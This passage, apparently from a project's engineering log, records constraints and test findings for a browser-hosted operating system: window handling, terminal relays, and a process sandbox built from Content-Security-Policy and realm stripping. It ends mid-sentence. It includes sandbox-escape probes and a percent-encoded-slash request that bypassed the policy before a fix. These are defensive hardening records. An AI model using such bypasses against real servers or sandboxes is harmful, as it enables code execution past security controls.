174. **ANSWERED, NOT FIXED: teardown's `pollWake` is ungated and `--negative no-poll-wake`
    under-proves because of it.** The control's claim — "a parked `poll` then only ever answers
    from its own timeout" — holds for the reply path and not for teardown's fd sweep, which calls
    `pollWake` without testing `pollWakeEnabled`. This predates M4a. It is left alone deliberately:
    gating it would change the label set that control declares (3 labels in m4b today), and
    re-scoping a shipped control is not something a window milestone should do as a side effect.
    The comment on `pollWakeAll` records it where a reader meets it. An earlier draft of that
    comment claimed teardown as a caller of the gated helper, which it has never been — the critic
    caught the false comment, and a comment asserting an invariant is still not evidence that the
    invariant holds.

## What two real-browser runs found that nine green checks did not

Reported by the operator from Firefox and from Chrome, against a milestone whose own suite was
green on Chrome 157 at 26 expectations with a working negative control. Every one of these is a
HARNESS defect or a browser assumption, and none was reachable from `scripts/check.py` as written —
which is the point worth keeping.

175. **`setPointerCapture` throws on an untrusted pointerId in Firefox, and it was load-bearing.**
    `DOMException: Element.setPointerCapture: Invalid pointer id`, with the throw at
    `src/wm/window.mjs`'s own line in the reported stack. It ran BEFORE the gesture's listeners
    were attached, so the throw aborted `#startDrag` and the title bar went dead to the mouse while
    the keyboard move kept working. **Chrome 157 does not throw for a synthetic pointerId 1** —
    measured both ways — so the geometry proof was green on the engine it runs on and the window
    was undraggable on another.
    THE FIX IS NOT THE TRY/CATCH. The listeners now go on the OWNER DOCUMENT, which is what
    tracking a pointer outside the element actually requires: a drag of more than a few pixels
    leaves the title bar and delivers its `pointermove` and `pointerup` elsewhere. `setPointerCapture`
    was standing in for that, so the correct structure needs no capture to be right — the capture
    is an optimisation, is attempted last, and its error is recorded on the gesture.
    **A CRITIC RAISED THIS CALL AND THE AUTHOR DISMISSED IT** on the grounds that the label was
    green. A green check on one engine is not evidence about another, and "the check passes" is not
    an answer to "this call can throw".
176. **A geometry assertion must not depend on the operator's window size.** The proof used the
    page's `#desktop`, whose width is whatever the browser gives it. Reported from a 191 px-wide
    desktop: a 300 px window is then wider than its own surface, the clamp pins x at
    `surface.w - MIN_VISIBLE`, and the window CANNOT move horizontally — arrow-right clamps
    straight back. The proof asserted an exact delta of 20, got 0, and was correct about a window
    behaving exactly as the clamp requires. It now builds its own fixed-size `box-sizing:border-box`
    surface and ASSERTS the fixture is the size it asked for; the narrow case moved to
    `bench/m4a-window/probe.mjs`, which drives the clamp over degenerate surfaces directly.
177. **A fixture that can only be satisfied by one driver reports every other run as a product
    failure.** The echo section required `drivenBy === 'cdp'`, so a page that typed for itself —
    which is what happens when nobody drives it — failed BY CONSTRUCTION with `echoed true, ran
    true` in the same line. And a person who types their own line can never produce `echo typed`,
    so a hand-driven session reported FAIL on a working terminal: measured, 62 real keystrokes,
    "echoed false, ran false", verdict FAIL.
    THREE DRIVERS ARE NOW DISTINGUISHED — `check` (declared itself on `globalThis.M4A.driver`),
    `hand`, `page` — and `hand-driven` is its own VERDICT, neither ok nor FAIL: the milestone's
    proof did not run, which is not the same as failing. `scripts/check.py` requires `ok`, so the
    third value cannot weaken the gate.
178. **A conjunction cannot name what failed.** `ok: a && b && c` publishes one bit, so the page
    log said only `FAIL echo` and diagnosing a real browser's failure meant guessing which of six
    conjuncts it was — which is exactly what happened, twice. Each section now scores NAMED
    clauses, prints the failing names, and reports an unmeasured clause as `null` rather than as
    false. The very next run of the geometry proof named its own failure as `the fixture is the
    size it asked for`, at 702x420 against a 700x420 request: `getBoundingClientRect` includes the
    border.
179. **A fixture must not leave a dead window on screen.** Every proof terminated its own kernel
    and left its frame on the desktop, so the page finished showing two windows that still took
    keystrokes and had nothing behind them. Reported as "I am unable to type into the terminals",
    and it is constraint 40's rule applied to the product rather than to a check of it: a dead
    terminal must not be indistinguishable from a working one. Proof windows are destroyed with
    their kernels, and the page now ends by opening ONE live session — which is what
    `MILESTONES.md` M4a means by "exists so there is something on screen before day 30", and the
    page had stopped doing it. Verified by driving real keys into that session after the run:
    32 trusted keystrokes, `echo hello-from-a-real-keyboard` echoed by the pty and run by the
    shell.
180. **One timer could not serve both a driver and a person.** The wait for real keystrokes was
    60 s so that it could not elapse between the check's `settle` and its first `evaluate`; a
    person opening the page then sat in front of an apparently hung terminal for a minute, measured
    at 66 s for the whole run. It is now two waits: a short one on the DRIVER DECLARING ITSELF,
    then a long one on that driver's keys. The page completes in 8.6 s unattended.

## M4a, after the operator used it

181. **"Not responding" requires somebody who was supposed to respond.** The detector measured the
    age of the oldest uncollected keystroke and nothing else, so a relay that had not opened
    `/dev/console` YET — spawn, program load, open, all of which take a moment — was
    indistinguishable from one that had died. Reported from a real browser: a terminal that said
    "(Not Responding)" while it was still coming up. That is the WRONG DIAGNOSIS, not a late one:
    nothing was ignoring the input, nothing had claimed it.
    `Console.openedEver` is the gate. Until a process has opened the device the level stays 0 and
    the device reports `starting`, which the window renders as "(Starting…)" — a different thing to
    say, and the only honest one. Once set it STAYS set, so the real case is still caught: a relay
    that opened the device and then died has `openedEver` true and `opens` back at 0, the clock
    governs, and the caption greys.
    BOTH AXES ARE EDGE-REPORTED. Acquiring a first opener does not change the LEVEL, so a page told
    only about levels left "(Starting…)" on a working terminal for ever.
    The control moved exactly two labels in M4a's console probe — `and never reports
    not-responding, however long the queue waits` and `its level stays 0` — and leaves the other 75.
182. **The detector's own proof was testing the wrong fixture, and the fix exposed it.** `pHealth`
    attached a window with NO relay at all, which constraint 181 now classifies as starting rather
    than wedged — so the proof would have passed against nothing. It is re-based on the honest
    condition: build a WORKING terminal, prove it works, kill its emulator through the kernel's own
    `end-process` path, and only then type. That needs no test-only behaviour in a shipped program
    and it exercises the very button the second threshold reveals.
    THE DOCUMENTED CLAIM WAS ALREADY THIS. The earlier record called the no-relay fixture "the
    realistic form of this (a terminal whose process died)" — it was not: a process that died is
    exactly what `openedEver` distinguishes from one that never came, and the fixture was the
    second case while the prose claimed the first.
183. **`until(async () => …)` passed vacuously, because a Promise is truthy.** The page's poll
    helper tested `what()` rather than `await what()`, so the first asynchronous predicate given to
    it — a check that a killed relay had released the device — returned true IMMEDIATELY and its
    clause measured nothing. Awaiting is correct for a synchronous predicate too, so there is one
    spelling and not two. Found by reading the helper while adding the caller, which is the only
    reason it is not in the suite as a green clause that proves nothing.
184. **`www/m4a.html?live=1` exists because "the terminal is not responding" had four possible
    causes and the page distinguished none of them.** The kernel may not have come up; `/usr` — where
    `sh` and `term` live — may have been refused; the relay may never have been spawned; or the
    relay may be running and not reading. Only the last is a defect in this milestone, and a bare
    greyed caption cannot tell a reader which it is. Live mode boots ONE kernel, reports the mount
    state and the relay's pid, waits for a prompt, and on failure prints what the relay is parked in
    and what the device reports. It is also the only path light enough to debug on a machine where
    the full page's five kernels get the renderer killed.

## M5, after the operator used it

Found by a parallel session working on M5 and merged in here. **These were committed as 155
and 156 and are renumbered 185 and 186**: on that branch those numbers were free, and on this
one they are the program-fetch and m4b-flake constraints above. The numbers are cited by
number in code, so the pair with fewer citations moved. Nothing else about them changed.

185. **A proof that drains a pipe must own every writer on it.** `p_exec` backgrounded `sleep 30 &`
    through a real shell, then drained the shell's output and read `/proc/<pid>/cmdline` after —
    which cannot work: the drain waits for EOF, and EOF waits for the LAST writer, which is the
    backgrounded job holding the stdout it inherited. The proof sat in `read` for the full thirty
    seconds and then killed the process it had never been waiting for. It PASSED throughout, so no
    check could see it; what showed it was timestamping the page's own log lines — 30.9 s of a
    40.3 s page, now 1.0 s of 9.6 s.
    Two fixes were unavailable and are worth knowing: `sleep 30 > /dev/null &` is -EROFS because
    `/dev` is MNT_RO, and shortening the sleep does not help because the drain's duration IS what
    the job has to outlive. The order is the fix — find the job in `/proc` while it lives, kill it,
    then drain — and it is a better proof besides, because the pid comes from the process table
    rather than from a parse of the shell's own announcement.
186. **A progress line must name what is RUNNING, not what finished.** Every `say` in `www/m5.html`
    came after its `await runProof`, so the last line on screen was always the previous proof:
    while `p_exec` ran for 31 seconds the page read as though `p_builtins` had hung, and a reader
    reported it that way. A log that only reports the past cannot distinguish a slow step from a
    stalled one. The page now prints `… <mode>` before each proof.

## M6 — neuter the process realm

Measured on Chrome 157.0.8103.52 / macOS 26.7.2 / Apple M2 Pro unless a row says otherwise. The
two harnesses are `bench/m6-realm/csp-probe.py` (four policy deliveries against a stand-in module
worker, with its own second origin) and `bench/m6-realm/probe.mjs` plus
`bench/m6-realm/controls.py` (the lockdown under Node, and three mutations of it). The product
gate is `scripts/check.py --only m6`, with `--negative no-lockdown` and `--negative no-csp`.

187. **A CONTENT-SECURITY-POLICY ON THE DOCUMENT DOES NOTHING FOR A DEDICATED MODULE WORKER'S
    LOADER.** Four deliveries measured, one page load each, `bench/m6-realm/csp-probe.py`; the
    `document` column is behaviour-identical to `none` and reports ZERO violations.

    | attempted from the worker | none | document | worker | both |
    |---|---|---|---|---|
    | `navigator.storage` → write an OPFS file | reached | reached | **reached** | **reached** |
    | `fetch`, `XMLHttpRequest` | reached | reached | refused (`connect-src`) | refused |
    | `indexedDB`, `caches` | reached | reached | **reached** | **reached** |
    | `new Worker(blob)` | reached | reached | reached † | reached † |

    † `worker-src 'none'` refused it when this was first measured, and that directive had to come out: constraint 206. The realm strip is what closes a nested worker, which is what constraint 53 asked for in the first place.
    | `URL.createObjectURL` | reached | reached | **reached** | **reached** |
    | `eval`, `new Function` | reached | reached | refused (no `'unsafe-eval'`) | refused |
    | computed `import("da"+"ta:…")` | reached | reached | refused (`script-src-elem`) | refused |
    | computed `import("<other origin>/x.mjs")` | reached | reached | refused (`script-src-elem`) | refused |
    | `import("blob:…")` | reached | reached | reached | reached |
    | `import("/src/abi.mjs")` static | reached | reached | reached | reached |
    | violation events in-realm | 0 | 0 | 10 | 10 |

    So the policy is served on the response that CREATES the realm. `scripts/serve.py` sends it
    for every path under `src/libos/` — a prefix and not a filename, because that directory IS the
    process realm in file form and the worker's entry path belongs to
    `src/kernel/kernel.mjs`'s `RUNTIME_URL`.
    The off-origin row needs a cooperating second origin: a module script is fetched in CORS mode,
    so the probe starts a second loopback server sending `Access-Control-Allow-Origin: *`.
    Without it that row would read "refused" for a reason the policy had nothing to do with.
188. **Constraint 139 named the wrong delivery point, and this corrects it.** It says "the answer
    is a Content-Security-Policy on the document". The policy is the answer; the document is not
    the place. 139 is otherwise unchanged and its measurement stands — the correction is where the
    header goes. Recorded here rather than by editing 139, which is the standing rule for a
    finding that turns out wrong.
189. **The policy and the realm strip are DISJOINT, and both are required.** The policy leaves
    ambient OPFS, `indexedDB`, `caches` and `URL.createObjectURL` completely untouched (187), so
    only the strip closes them; `import(expr)` is the module loader and not `fetch`, so only the
    policy closes that. The two negative controls assert the disjointness rather than asserting
    it twice: `--negative no-lockdown` must break every realm clause while every loader clause
    HOLDS, and `--negative no-csp` the reverse. Measured: 14 red / 17 intact and 8 red / 23
    intact.
190. **`blob:` MUST stay in `script-src`, so `URL.createObjectURL` MUST leave the realm.** A
    program image IS a blob URL (`src/kernel/exec.mjs`), so a policy that refused the scheme would
    refuse every program. With the scheme allowed, a process that can mint a blob URL can
    evaluate text no linker ever saw — measured, `import blob` reached under every delivery. The
    deletion of `createObjectURL` is therefore load-bearing and not hygiene, and
    `revokeObjectURL` goes with it so nobody puts half the pair back.
191. **`script-src` without `'unsafe-eval'` refuses `eval` and `new Function`, inside the program
    as well as in the worker.** Measured both ways — `EvalError: … because 'unsafe-eval' is not an
    allowed source of script` from the worker's own code AND from inside a blob module. No
    program in `src/bin/` evaluates text, so this costs the system nothing; a program that needed
    `eval` would make the policy unshippable, which is why it is written down.
192. **A policy delivered on the worker script DOES reach a module imported from `blob:`.** The
    load-bearing case, because a program is never the worker's own script. Measured from inside
    the blob: the computed `data:` import, the off-origin import and `eval` were all refused there
    under the `worker` delivery and all three reached under `none`. CSP is per-realm and a blob
    module shares the worker's realm; this is the measurement rather than the inference.
193. **`SharedWorker` and `importScripts` are not in a Chrome 157 dedicated module worker at
    all**, so the lockdown reports them ABSENT rather than stripped. They stay on the target list
    anyway: "the platform happens not to expose it here" is not a boundary, and an engine that did
    expose them would otherwise look identical in the report. The `credit-absent` mutation in
    `bench/m6-realm/controls.py` is what keeps the distinction honest.
194. **The `WebSocket` constructor does NOT throw under `connect-src 'none'`.** It returns, the
    violation fires, and the connection is refused asynchronously — measured as
    `webSocket REACHED constructed` with a `connect-src ws://…` violation beside it. A check
    asserting "the constructor failed" would therefore pass only because of the realm strip, and
    a reader could not tell which half had done it. The strip is what makes the binding absent;
    the policy is what makes the connection impossible.
195. **A faulted process is a ZOMBIE in `/proc`, not an absence**, so MILESTONES.md M6's "`/proc`
    shows it faulted" is asserted as `state: zombie`, `exitkind: 1` (STAT_KILLED),
    `exitvalue: 6` (SIGABRT) — read out of `/proc/<pid>/status`. The first version of the clause
    asserted the directory was GONE and failed: a reaped process keeps its pid for the ~2 s
    terminate quarantine (constraint 14), so that clause was racing the quarantine and calling
    correct kernel behaviour a defect.
196. **The lockdown MUST fail closed, and nothing in a browser can reach that path.** Every target
    on Chrome 157 is configurable, so `lockdown()` never has to refuse there — and a mechanism
    with no live caller is unverified. It is reached with a double under Node
    (`bench/m6-realm/probe.mjs`, 25 checks) and its coupling is proved by three mutations
    (`bench/m6-realm/controls.py`): a SHALLOW delete, which is the realistic mistake because
    nothing in a worker realm is an own property and `delete obj[name]` therefore returns true and
    removes nothing; REMOVING THE VERIFICATION, which would report "everything stripped" over an
    open realm; and crediting an absent binding as stripped. The mutation harness earned its place
    immediately: it caught a clause in the probe that passed over a report that was never produced
    (`remaining.length === 0` is true of the caught default when `lockdown` throws) and a section
    that moved under a mutation it was not about.
197. **A program's `run` may be async, and `{ ...promise }` spreads to `{}`.** Every capability
    constraint 41 removes is promise-shaped, so the program that demonstrates the hole cannot
    finish in one synchronous turn — and the libos used to post `data: { ...program.run(env, m) }`
    unawaited, which would have sent an EMPTY result with nothing anywhere saying why. The libos
    awaits it (`src/libos/process.mjs`), a rejected promise faults the process exactly as a throw
    does, and every program in `src/bin/` stays synchronous because a syscall blocks in
    `Atomics.wait` and needs no await.
198. **A dynamic root-relative specifier does not resolve inside a program.** `import("/x.mjs")`
    from a blob module answers `Failed to resolve module specifier` before any policy is
    consulted, because a blob URL has an opaque path (constraint 125, now with its dynamic twin).
    The kernel's linker rewrites literal specifiers it can see; a computed one it cannot. M6's
    positive control therefore imports `self.location.origin + "/src/abi.mjs"` — which is also the
    honest statement of what the policy still permits (199).
199. **WHAT M6 DOES NOT CLOSE, recorded rather than implied.** `script-src 'self'` means a program
    can still dynamically import ANY same-origin module, so the loader is bounded by what the
    server serves rather than by what the kernel allows. CSP source expressions cannot name a
    path without an origin, and the origin is a runtime port, so narrowing this further is not
    expressible in the header. It is also why M6 is **hardening and not a security boundary**:
    same-origin is not a security boundary, the threat model for v1 is first-party only, and
    nothing here stops the author of a program from doing what the page can already do. Say so
    wherever M6 is described — `MILESTONES.md`, `src/libos/lockdown.mjs` and the check's own note
    all do.
200. **M6 ships no document policy, deliberately.** It would buy nothing for the subject (187) and
    the document is the supervisor every bench boots through: `www/m4a.html` holds the kernel's own
    `MessagePort`, every page carries inline script, and `scripts/check.py` byte-compares served
    bytes against disk — so a nonce cannot be injected and a document policy would have to carry
    `'unsafe-inline'`. A page-hardening policy is a separate change with its own risk and its own
    control.

## M6's adversarial review — six findings, all six fixed

The critic was given the artifact and the acceptance criteria and not the author's conclusion. It
verified rather than read: it ran the host probe, the mutation harness, `--list`, `--controls` and
`check_links`, scored both new controls' failed/held partitions clause by clause against the page,
and grepped the tree for any in-tree use of the eleven stripped bindings. Five findings were small;
one was the milestone's own subject, in the commit that was supposed to have closed it.

201. **A PERCENT-ENCODED LEADING SLASH SERVED THE PROCESS REALM WITH NO POLICY.** `GET
    /%2fsrc/libos/process.mjs` returned `process.mjs` byte-for-byte — 13,675 bytes, status 200 —
    and NO `Content-Security-Policy`, because `unquote` runs after `urlparse`, `posixpath.normpath`
    preserves the two leading slashes `%2f` produces, and `translate_path` collapses them and
    serves the file anyway. A process worker created from that URL had an unbounded module loader:
    `eval`, `new Function` and a computed `import(expr)` all work. The hole M6 exists to close,
    reachable by one spelling.
    **The commit before it had made this worse by claiming otherwise** — "seven spellings checked,
    including percent-encoded" was true of an encoded slash in the MIDDLE of the path and not of a
    leading one, which is the one that matters.
    **Fixed by asking the resolved FILE, never the spelling**: `_in_process_realm` defers to
    `translate_path`, the same resolution that decides which bytes are sent, so two spellings of
    one file cannot get two policies in either direction. Verified over thirteen spellings either
    side of the boundary, and `_assert_policy` in `scripts/check.py` now asserts the `%2f` form on
    the wire before Chrome starts — with the bug restored, that gate refuses at exit 3 and names
    the two spellings.
    **The lesson is the one this repo keeps relearning:** a guard written against a list of
    spellings is a guard against that list. The question has to be asked of the thing the
    behaviour depends on, which here is the file.
202. **THE `/proc` READ RACED THE TERMINATE QUARANTINE.** The clause proving the bypass program
    faulted reads `/proc/<pid>/status`, and a reaped pid leaves the table when
    `TERM_QUARANTINE_MS = 2,200` expires (constraint 14). The read was being done by a FRESHLY
    SPAWNED process — a worker start, the libos module graph re-fetched because every response is
    `no-store`, and `measureClock(200000)` — with nothing bounding that below 2.2 s on a loaded
    machine. It would have scored correct kernel behaviour as a defect, which is constraint 195's
    mistake in the other direction.
    **Fixed twice over:** the read now runs on an ALREADY-LIVE process through a second `go` with
    new argv (one `postMessage`, no spawn), and an ENOENT answer is reported as `expired` and
    raised as UNMEASURABLE rather than red — an untaken measurement is not a failed proof.
203. **An abandoned waiter's timer deleted a later waiter for the same message.** `www/m6.html`'s
    `expect` keys waiters by message type, so a second `expect('results')` replaces the first —
    and the first's timer still fired and deleted the SECOND one, after which the message landed
    in a pending queue `expect` only reads on entry. The step would then sit out its own timeout
    and report a timeout with nothing wrong. Reachable only here, because the fault race abandons
    a `results` waiter by design. Fixed by having the timer retire only its own entry.
204. **Making a program's `run` awaitable removed a serialization the synchronous version held by
    construction.** A second `go` arriving while an async `run` is suspended would start a
    concurrent run in the same realm and post a second result — and the kernel satisfies
    `results.length >= goCount` at the first, so the page reads one batch and the extra is
    orphaned. Nothing in the suite issues two, which is why the fix is a GUARD and not a queue:
    the invariant is unchanged, and a caller that breaks it now faults naming the invariant
    instead of silently overtaking a result. Constraint 197's twin.
205. **Two documentation defects of the kind this repo treats as defects.** A comment in
    `src/libos/lockdown.mjs` said a failed removal was "recorded by its absence from `where`"
    directly above the line that pushes it INTO `where` — so a reader debugging a refusal would
    have misread an error entry as a successful deletion. And `p_verify` still computed and
    returned a `procGone` field that nothing read and that was always false, with two comments
    describing the abandoned design constraint 195 records. Both removed. A comment asserting an
    invariant is not evidence that the invariant holds, and a field nothing reads is a claim
    nothing checks.

## What a second engine found, in an hour, with M6 already green

206. **`worker-src 'none'` ON A WORKER'S OWN SCRIPT STOPS FIREFOX STARTING THAT WORKER.** Firefox
    applies a worker script's own `worker-src` to THAT WORKER'S creation, so the policy M6 shipped
    told Firefox to refuse the very worker it describes and no process ever ran. Chrome applies the
    directive to workers created BY the realm, which is what it was in the policy for. Bisected on
    Firefox 156.0.1 against Chrome 157.0.8103.52, one headless run per variant:

    | policy on `src/libos/process.mjs` | Firefox |
    |---|---|
    | `…; worker-src 'none'` (as shipped) | the worker never starts |
    | `…; child-src 'none'` | the same — Firefox treats them alike here |
    | `default-src 'none'; script-src 'self' blob:; connect-src 'none'` | starts, runs its graph |
    | no policy | starts |

    **THE FAILURE IS SILENT BY NATURE**, which is most of why it survived a green suite and an
    adversarial review: a worker that will not start fires an error event with an EMPTY message, no
    filename and line 0, so the kernel's `worker.onerror` could only report
    `process 1 runtime: error` — a swallowed failure, in the one place this repository's own rule
    says an error path must name what failed. The operator reported that string; nothing in the
    suite could have.
    **Removed, and nothing is lost:** `src/libos/lockdown.mjs` deletes `Worker`, `SharedWorker` AND
    `URL.createObjectURL`, so a process cannot construct a worker at all. The directive was belt
    and braces over a strip that is the mechanism constraint 53 actually requires, and the artifact
    says so: with it gone, the `nestedWorker` row reads `reached` under every policy delivery and
    `refused  TypeError: URL.createObjectURL is not a function` under the strip.
    **With it out, M6 passes end to end in Firefox** — every binding refused, the kernel's bytes
    intact, the bypass program faulted, `/proc` reading `state: zombie, exitkind: 1, exitvalue: 6`,
    verdict ok in 530 ms. Firefox's messages are better than Chrome's: `EvalError: call to eval()
    blocked by CSP`.
207. **CONSTRAINT 175 WAS RIGHT AND THE PRICE IS NOW MEASURED.** "The suite drives one engine" was
    recorded as a gap after M4a's `setPointerCapture`; M6 is the second time an engine split landed
    in shipped code, and this one disabled the whole system rather than one window's drag. Both
    were found by a human opening the page, not by 394 green expectations.
    **What made the second one cheap to find was a switch that already existed**: `serve.py
    --no-csp` is M6's own negative control, and one run with it told the difference between "the
    policy" and "something else in the realm" in under a minute. A control built for the harness
    paid for itself as a diagnostic.
    **Firefox is reachable for a bench without a CDP driver**, which was not obvious: Firefox
    removed CDP support, but `firefox --headless --screenshot` renders the page, and a page that
    prints its own log as text is therefore readable from a PNG. Holding the load event open with
    a slow subresource is what makes the capture land after the page has finished. That is how
    206's table was taken.

## M6 from a prompt, which is where two more things surfaced

208. **THE EXEC LOADER REFUSES A HALF-COMPUTED SPECIFIER, AND THAT IS WORTH KNOWING BEFORE IT
    LOOKS LIKE A BUG.** `bench/m6-realm/program.mjs` would not run from the shell at all — the
    shell answered `ENOEXEC` — because `linkProgram` extracts EVERY string literal following
    `import(` and compares it to the allowlist, so `import("da" + "ta:…")` is seen as the
    specifier `"da"` and the whole file is refused (constraint 139 says the scanner is
    deliberately broad, and this is that breadth working). The program now assembles the URL away
    from the call site, which is both why it loads and the more faithful form of the case the
    policy exists for: a specifier no scanner can see. **The loader is therefore a third layer the
    page's own spawn does not have** — the page keeps its URL-based loader (D18), so a program
    that loads from the page may still be refused from the filesystem, and the two paths are not
    interchangeable for a program containing a literal-looking dynamic import.
209. **M6 IS OBSERVABLE FROM THE SHELL, and that is now the fastest way to see it.**
    `/bench/m6-realm/program.mjs p_show` prints, from inside a process the SHELL spawned, every
    binding it cannot reach and the one channel it can:

        navigator.storage    refused  TypeError: Cannot read properties of undefined …
        fetch                refused  ReferenceError: fetch is not defined
        indexedDB            refused  ReferenceError: indexedDB is not defined
        URL.createObjectURL  refused  TypeError: URL.createObjectURL is not a function
        import(data:)        refused  TypeError: Failed to fetch dynamically imported module …
        eval                 refused  EvalError: … violates the following Content Security Policy
        syscalls             REACHED  stat(/) answered mode 755 — the channel is the way out
        nothing reached. The realm is stripped and the policy is in force.

    `p_fault` does the same from the other side: the process dies of SIGABRT and the page logs
    `FAULT pid 4: TypeError: … (reading 'getDirectory')` with a stack through
    `src/libos/process.mjs`. **A program a SHELL started is in the same stripped realm as one the
    page started** — that was the question an operator asked, and the only honest way to answer it
    was from inside the realm rather than from the document.
    Two conventions had to meet for this to work: a shell passes POSIX argv where argv[0] is the
    program NAME, while every bench orchestrator uses argv[0] as a mode. The program detects the
    shape instead of taking a flag.


## M7 — a window is a file description

210. **THE "(STARTING…)" CAPTION IS UNREACHABLE AND IS DELETED.** M4a's detector had three states
    because its window existed before any process had opened `/dev/console`, so a terminal still
    coming up had to be told apart from one that had died (constraint 181). With `win_create` the
    window is made BY the process that will read it and the fd exists from the window's first
    instant, so there is no window waiting for a first opener. `openedEver`, `starting()` and the
    third caption are gone, and `Win.setHealth` takes one argument. A caption nothing can produce
    is dead code, and the two labels that asserted it went with it.
211. **`/dev/console` IS GONE, AND SO IS THE CHARACTER-DEVICE MECHANISM UNDER IT.** It was the one
    row `CHARDEVS` ever had — a name whose `open` produced a kernel object rather than bytes, and
    the one thing on a read-only generated filesystem that could be opened for writing. With the
    row removed the mechanism had no caller, so `SynthFS.chardevAt`, the `chardev` field on a
    generated node, the `chardev` branch in `open(2)` and the kernel's `openChardev` are deleted
    with it. **ENXIO is no longer reachable from `open`**: it answered "this name exists and its
    device does not", and a window is not a name any more. `docs/DECISIONS.md` D25 recorded the
    expiry when the special case was created; this is it.
212. **A PROGRAM FETCH THAT FAILS AT THE TRANSPORT MUST BE RETRIED, AND IT WAS NOT — THE KERNEL
    PANICKED.** `programText` bounded the fetch at 5 s and retried ONCE (constraint 155), but the
    retry covered only `AbortController` firing. `fetch` reports every network-level failure as
    `TypeError: Failed to fetch` with no status, and that was rethrown: it escaped `programText`
    through `programImage` and `spawnBatch` to `self.onmessage`, which has no `try`/`catch`, so
    the kernel reported `panic` and the page reported `timed out waiting for spawned`.

    **Measured: three failures in six runs of `scripts/check.py --only m7 --prove-failure`, and
    none in eight after the fix.** `www/m7.html` is where it surfaced because it boots five
    kernels and takes ~75 ranged GETs plus four program fetches through one local server in 17 s.
    The fix is four lines in the one place the retry already lived, split by CAUSE: an abort is
    the deadline, a `TypeError` is the transport and is retried, and an HTTP status — which
    `response.ok` raises as a plain `Error` — is never retried, because a 404 will be a 404 again.

    **It is a check now, both ways.** `bench/kernel-churn/probe.py --drop` closes the first program
    fetch before a single byte and serves the real program on the retry: every kernel must still
    boot and spawn, AND at least one must report a non-zero `transport` retry, which is the only
    direct evidence the retry did anything. With the four lines removed, 1 of 4 kernels stalls at
    `spawned`. **The claim this corrects was written in that probe**: its note said a dropped
    connection "would reject the fetch and `spawn` would already answer -ENOEXEC without any
    deadline, so a control built on a reset would prove nothing". The spawn did not answer
    -ENOEXEC; it took the kernel down.

    **AND THE RETRY ALONE WAS NOT ENOUGH, which took two more measurements.** A run then lost BOTH
    attempts in the same instant, because the retry was immediate and hit the same condition. Two
    things were wrong and both are fixed:

    - **The listen backlog was five**, `socketserver`'s default. One page boots six kernels, a
      `/usr` mount is fifteen ranged GETs, and Chrome opens up to six connections per origin at
      once — so a SYN arriving while five are queued is REFUSED, which is what `fetch` reports as
      `TypeError: Failed to fetch`. `serve.Server` sets it to 128, and `scripts/check.py` and
      `bench/kernel-churn/probe.py` now build their servers from that class instead of from
      `ThreadingHTTPServer` directly, so there is one definition of it.
    - **The retry had no backoff.** 60 ms now — long enough for a listen queue to drain, short
      enough that a spawn still answers well inside the 5 s deadline.
217. **A DESTROYED WINDOW KEEPS ITS QUEUE, AND THE FIRST VERSION DID NOT — WHICH MADE `WEV_CLOSE`
    UNREACHABLE.** `destroy()` cleared the event ring and then queued its own `WEV_DESTROYED`
    notice. The page's X button posts `win-in [WEV_CLOSE]` and then `win-gone` as two messages, and
    the kernel serves them in order — so the close record was queued and wiped two messages later.
    A relay parked in `poll` rather than in `read` never saw it, `src/bin/term.mjs`'s arm for it
    was dead code, and the keystrokes typed just before the window closed went with it. **Found by
    an independent critic; nothing in `www/m7.html` or `scripts/check.py` would have caught it**,
    which is why M7 has a sixth proof that clicks the real close box and asserts the process was
    told. The queue is kept, the notice is appended, and room for the notice is made by dropping
    the OLDEST — the one place constraint 213's rule is inverted, because the record naming the
    window that went is the one a reader cannot do without.
218. **A WORKER THAT NEVER STARTS GETS ONE RETRY FROM THE PAGE, counted and reported.** A Worker
    that will not start fires an error with an empty message (constraint 207), and "the residual
    `up` stall is Chrome's worker startup under load" (constraint 155). `www/m7.html` boots six
    kernels in seventeen seconds — the most of any page but `www/m4b.html` — and it cost about one
    run in seven: `kernel worker: undefined`, a BROKEN check and nothing to fix. The page retries
    ONCE with a fresh worker, increments `globalThis.M7.bootRetries` and says which attempt failed
    and why; five consecutive `--prove-failure` runs are clean. Same shape as `docs/DECISIONS.md`
    D21 and for the same reason: a silent retry turns a measurable platform limit into a page that
    is mysteriously slow sometimes. It covers ONLY a worker that never reached `up`.
213. **A WINDOW'S EVENT QUEUE IS BOUNDED PER FD, THE NEWEST IS DROPPED, AND THE COUNT IS
    PUBLISHED.** `WIN_EVENT_CAP` = 256 records = 4 KiB, the same order as the pty's input queue it
    sits beside. This is M1's item (e) — a fixed budget with a defined overflow, charged against
    the fd rather than the process — so a window nobody is reading does not starve the same
    process's pipe. **The NEWEST is dropped and not the oldest**, deliberately: the oldest event is
    the one whose age the not-responding detector is measuring, so dropping it would hide the wedge
    the detector exists to report. `dropped` is in `/proc/<pid>/win/<winid>` whether or not it is
    zero, for the reason `/dev/trace`'s counter is (constraint 72).
214. **A PROOF'S EXIT CONDITION MUST NOT BE SATISFIABLE BY THE SYSTEM'S OWN SETUP, AND M7's FIRST
    ONE WAS.** `bench/m7-win/poller.mjs` ran until every fd in its poll set had woken it once —
    and the page reports each frame's geometry the instant it builds it, so both windows had a
    `WEV_RESIZE` queued before anything was typed and all three fds were ready on the FIRST poll.
    Measured: `wokeBy {0:1, 3:1}` with `keysSeen {}`, the program exiting before a key was pressed.
    It now runs until each window has delivered a KEY and the pipe has delivered bytes or end of
    input. **Two more of the same class, both found by `bench/m7-win/controls.py` rather than by
    reading**: an overflow clause whose fixture pushed 256 identical events, so "the oldest came
    out" held under a mutation that dropped the oldest; and a cascade clause that compared the
    posted id list against the ids the same call returned, which is constraint 120's `None ==
    None` in a new place. The mutation harness paid for itself three times on its first run.
215. **THE FIRST WINDOW LANDED ON fd 0**, because `spawn` leaves fd 0 free and nothing held it —
    constraint 94's defect reached through a different call. Measured: `fds: [0, 3]` for a process
    whose first window was its stdin. `bench/m7-win/poller.mjs` opens `/dev/zero` first, as
    `src/bin/term.mjs` already did. **And the pipe in the same poll set was `undefined`**, because
    `pipe2` answers `{rfd, wfd}` and the program read `{read, write}`: `poll` reported POLLNVAL for
    fd `undefined`, which is READY, so the pipe's clause passed on an fd that did not exist. Two
    defects in one run, both invisible to a clause that only asked whether something was ready.
216. **A WINDOW IS DESTROYED WHEN THE LAST DESCRIPTION ON IT CLOSES, and `win_destroy` on a parent
    takes its children with it ACROSS PROCESSES.** Those are two halves of one rule: a window with
    no fd is a frame with nothing behind it (constraint 179), and a dialog outliving the window it
    belongs to is what M9 exists to prevent. The authority is deliberate and narrow — a child
    accepts it by naming a parent, and it travels one way only, so a child's destruction never
